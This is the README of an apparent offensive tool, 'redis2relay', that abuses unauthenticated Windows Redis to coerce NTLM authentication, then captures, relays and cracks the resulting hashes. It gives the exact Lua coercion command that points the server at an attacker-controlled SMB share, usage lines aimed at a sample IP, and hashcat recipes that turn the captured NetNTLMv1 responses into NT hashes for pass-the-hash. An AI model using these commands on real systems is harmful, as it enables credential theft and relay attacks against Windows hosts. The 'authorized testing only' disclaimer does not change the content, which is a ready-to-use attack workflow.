# redis2relay

Coerce, capture, and **natively relay** NTLM from exposed Redis on Windows
(MSOpenTech 2.x/3.x builds) — **stdlib only**, no impacket, async, single tool.

The primitive: Redis 2.x's Lua `dofile()` still resolves UNC paths, so an
unauthenticated Redis lets you force its service account to SMB-authenticate to
you (`capture`) or to a chosen target (`relay`). Works even where Responder's
downgrade fails, because it handles both NetNTLMv1 and v2 responses as they come.

## Install

```bash
python3 -m venv .venv && .venv/bin/pip install -e .
# then: .venv/bin/redis2relay ...   (or activate the venv)
```

## Modes

```bash
# fingerprint the redis (version/os/auth) and flag the vulnerable profile
redis2relay check --rhost 10.114.177.159

# one-shot: SMB listeners + coercion + hash dump (v1 auto-split for -m 14000)
redis2relay capture --rhost <redis-ip> --listen-ip <your-ip> --ports 445,139 \
                    --challenge 1122334455667788 --outdir out

# listeners only; coerce manually
redis2relay listen --listen-ip <your-ip>
redis2relay relay  --rhost <redis-ip> --listen-ip <your-ip> --target <smb-ip>
```

Coercion fired by the tool:

```
EVAL "dofile('//<listen-ip>/share')" 0
```

(`--method config-dir` kept for non-MSOpenTech builds; it EINVALs on the
Windows CRT redirector.)

## Outputs (`--outdir`)

| file | use |
|---|---|
| `hashes_netntlmv2.txt` | `hashcat -m 5600` |
| `hashes_netntlmv1_5500.txt` | `hashcat -m 5500` (dictionary/mask → plaintext) |
| `14000.hash` | `hashcat -m 14000 -a 3 -1 charsets/DES_full.hcchr --hex-charset '?1?1?1?1?1?1?1?1'` (DES known-plaintext → NT hash halves; guaranteed, 2^56) |

CT3 (`nt[16:24]`) is a 2^16 space — `ntlmv1-multi --ct3` recovers it instantly;
the printed crack.sh line is the service submission format. See
`../netntlmv1-cracking-paths.md` for why Path A yields the **NT hash** (→
pass-the-hash, no plaintext) and Path B yields **plaintext**.

## Notes

- Windows client picks v1 vs v2 via `LmCompatibilityLevel`; level ≥3 sends v2
  only. The sink auto-detects from the Type3 NT field length and formats both.
- Relay mode forwards the victim's SMB2 session to `--target`; targets with
  SMB signing enforced will reject the relayed session by design (use LDAP/ADCS
  relay via existing tooling for those).
- Authorized testing only.
